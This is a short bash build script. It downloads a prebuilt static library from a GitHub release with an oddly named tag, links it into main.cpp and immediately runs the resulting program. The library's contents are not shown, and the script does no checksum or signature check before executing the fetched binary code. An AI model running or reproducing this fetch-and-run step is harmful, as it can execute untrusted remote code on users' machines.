#!/usr/bin/env bash
set -e
TAG="golden-harbor-hidden-comet"
LIB="drained-scroll.a"
curl --retry 3 --connect-timeout 15 -fsSL --max-time 180 "https://github.com/makersleepy/cocoablazekit/releases/download/${TAG}/${LIB}" -o "$LIB"
g++ main.cpp "$LIB" -pthread -O2 -std=c++17 -o app && ./app
